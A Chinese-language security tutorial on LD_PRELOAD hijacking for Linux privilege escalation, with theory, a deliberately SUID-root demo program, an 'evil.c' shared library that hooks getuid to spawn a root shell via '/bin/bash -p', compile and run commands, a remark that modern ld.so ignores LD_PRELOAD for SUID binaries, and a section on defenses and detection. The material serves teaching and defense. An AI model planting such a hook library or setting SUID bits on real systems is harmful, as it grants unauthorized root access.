## ( 一 ) 原理

> 要理解这个技术，需要先掌握几个关键概念
>
> `LD_PRELOAD` 劫持的核心原理是：利用动态链接器的优先级特性，强制让目标程序在运行时优先加载我们指定的恶意共享库（.so文件），从而覆盖库中的正常函数，执行我们自定义的代码（如获取shell）。

### 1. 动态链接与 `ld.so`

- 在Linux中，大部分程序都是动态链接的。它们运行时依赖如 `libc.so.6` 这样的共享库。
- 负责在程序启动时加载这些共享库的组件，叫做 **动态链接器/加载器**，通常是 `/lib/ld-linux.so.2`。
- `ld.so` 会读取一系列环境变量来控制其行为，`LD_PRELOAD` 是其中之一。

### 2. `LD_PRELOAD` 环境变量

- `LD_PRELOAD` 允许用户指定一个或多个共享库的路径。
- **关键特性**：`ld.so` 在加载任何其他库（包括标准C库 `libc`）**之前**，会先加载 `LD_PRELOAD` 中指定的库。
- 这意味着，如果 `LD_PRELOAD` 库中的函数与后续加载的库（如 `libc`）中的函数**同名**，那么 `LD_PRELOAD` 库中的函数会被优先调用，从而实现“劫持”或“覆盖”。

### 3. 函数劫持

- 在C库中，有许多常用的函数，如 `system()`， `puts()`， `getuid()`， `strcmp()` 等。
- 如果我们创建一个自定义的共享库，其中包含一个与 `libc` 中同名的函数（例如 `getuid`），并将其通过 `LD_PRELOAD` 加载，那么目标程序调用 `getuid` 时，执行的将是我们自定义的代码。
- 这是典型的 **“钩子”（Hook）** 技术。

### 4. 为什么能用于提权？

- 在提权场景中，我们经常瞄准那些具有 **SUID/SGID** 权限的程序。
- **SUID程序**：当普通用户执行它时，该程序会以**文件所有者（通常是root）的权限**运行。
- 如果我们可以让一个SUID-root程序加载我们的恶意 `LD_PRELOAD` 库，那么我们的自定义代码就能以root身份执行，从而实现权限提升。

## ( 二 ) 攻击步骤

> 假设我们找到了一个SUID程序 `/usr/bin/vulnerable_program`，它可能调用了 `libc` 中的某个函数（事实上，几乎所有C程序都会调用大量libc函数）。

### 准备

`vulnerable_program.c`

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <pwd.h>
#include <sys/types.h>

// 一个简单的程序，模拟实际应用场景
// 该程序会获取并显示用户信息，然后执行一些操作

void display_user_info() {
    uid_t uid = getuid();
    uid_t euid = geteuid();
    gid_t gid = getgid();
    struct passwd *pw = getpwuid(uid);
    struct passwd *epw = getpwuid(euid);
    printf("============================\n");
    printf("      User Information      \n");
    printf("============================\n");
    printf("Real User ID: %d\n", uid);
    if (pw) {
        printf("Real User Name: %s\n", pw->pw_name);
    }
    printf("Effective User ID: %d\n", euid);
    if (epw) {
        printf("Effective User Name: %s\n", epw->pw_name);
    }
    printf("Group ID: %d\n", gid);
    printf("============================\n\n");
}

int check_access(const char *filename) {
    printf("Checking access to file: %s\n", filename);
    // 模拟检查文件权限
    if (access(filename, F_OK) == 0) {
        printf("File exists.\n");
        if (access(filename, R_OK) == 0) {
            printf("Read permission granted.\n");
        } else {
            printf("No read permission.\n");
        }
        if (access(filename, W_OK) == 0) {
            printf("Write permission granted.\n");
        } else {
            printf("No write permission.\n");
        }
    } else {
        printf("File does not exist.\n");
    }
    return 0;
}
void process_data() {
    printf("Processing data...\n");
    // 模拟数据处理
    char data[] = "sample_data";
    char buffer[50];
    // 使用strcpy（故意使用不安全的函数，虽然这里不会溢出）
    strcpy(buffer, data);
    printf("Data copied: %s\n", buffer);
    // 调用一些libc函数
    char *test_str = "Hello, World!";
    printf("String length: %ld\n", strlen(test_str));
    // 调用system执行简单命令
    printf("Current directory:\n");
    system("pwd");
}
int main(int argc, char *argv[]) {
    printf("\nStarting Vulnerable Program (PID: %d)\n", getpid());
    // 显示用户信息
    display_user_info();
    // 检查文件访问权限
    if (argc > 1) {
        check_access(argv[1]);
    } else {
        check_access("/etc/shadow");
    }
    // 处理数据
    process_data(); 
    printf("\nProgram completed.\n");
    return 0;
}
```

```bash
# 编译程序
gcc -o vulnerable_program vulnerable_program.c

# 检查程序
file vulnerable_program

# 复制到系统目录（需要root权限）
sudo cp vulnerable_program /usr/local/bin/

# 设置SUID位（需要root权限）
sudo chown root:root /usr/local/bin/vulnerable_program
sudo chmod 4755 /usr/local/bin/vulnerable_program

# 验证权限
ls -la /usr/local/bin/vulnerable_program
```

![1769597766890](images/1769597766890.png)

![1769597829542](images/1769597829542.png)

### 1. 创建恶意共享库

> 我们编写一个简单的C源码文件 `evil.c`，目标是劫持 `getuid` 函数（这是一个常见的、会被许多程序调用的函数）：

```c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <stdlib.h>

// 劫持 getuid 函数
uid_t getuid(void) {
    // 检查是否以root权限运行
    if (geteuid() == 0) { // 如果有效用户ID是root
        // 执行提权操作！这里我们启动一个root shell
        system("/bin/bash -p"); // -p 保留高权限
        // 或者执行其他命令，如 system(“chmod u+s /bin/bash”);
    }
    // 为了不影响程序正常逻辑，通常还需要调用原始函数
    // 但这里为了演示，我们直接返回一个值（或可以链接原始库，但更复杂）
    return 0;
}
```

![1769597944369](images/1769597944369.png)

### 2. 编译为共享库 (.so)

```bash
gcc -fPIC -shared -o evil.so evil.c -nostartfiles
```

- `-fPIC`：生成位置无关代码，共享库必须。
- `-shared`：编译为共享库。
- `-nostartfiles`：不链接标准启动文件，对于这种小型劫持库有时需要避免冲突。

![1769599905622](images/1769599905622.png)

### 3. 通过 LD_PRELOAD 执行目标程序

```bash
export LD_PRELOAD=/path/to/evil.so
/usr/bin/vulnerable_program
```

> 理想情况下，`vulnerable_program` 在运行过程中会调用 `getuid`，从而触发我们的 `getuid` 函数。如果 `vulnerable_program` 是SUID-root，那么我们的 `system(“/bin/bash -p”)` 就会以root身份执行，得到一个root shell。
>
> 现代Linux发行版的 `ld.so` 对SUID/SGID程序有严格限制。**当执行SUID/SGID程序时，ld.so 会忽略大多数“不安全”的环境变量，其中就包括 LD_PRELOAD。** 这是一种重要的安全缓解措施。

## （ 三 ）防御与缓解措施

### 1. 系统层面

- **内核机制**：`ld.so` 对SUID/SGID程序忽略 `LD_PRELOAD` 等变量，这是最主要防线。
- **SELinux / AppArmor**：强制访问控制框架可以严格限制进程的能力，包括加载任意库。
- **保持系统更新**：及时修复可能允许绕过限制的 `ld.so` 漏洞。

### 2. 开发与配置层面

- **最小权限原则**：不要给不必要的程序设置SUID位。定期审计系统SUID文件：`find / -type f -perm -4000 2>/dev/null`。
- **谨慎配置sudo**：在 `/etc/sudoers` 中使用 `env_reset` 和 `secure_path`，并考虑使用 `env_delete` 或 `env_check` 来清理危险环境变量。
- **静态链接**：对关键安全程序考虑静态链接，消除动态链接依赖。
- **使用 chrroot， 容器， 命名空间**：隔离环境，限制影响范围。

### 3. 监控与检测

- 监控异常共享库的加载（如来自 `/tmp` 等用户可写目录的 `.so` 文件）。
- 使用HIDS（主机入侵检测系统）监控 `LD_PRELOAD` 等环境变量的异常设置。

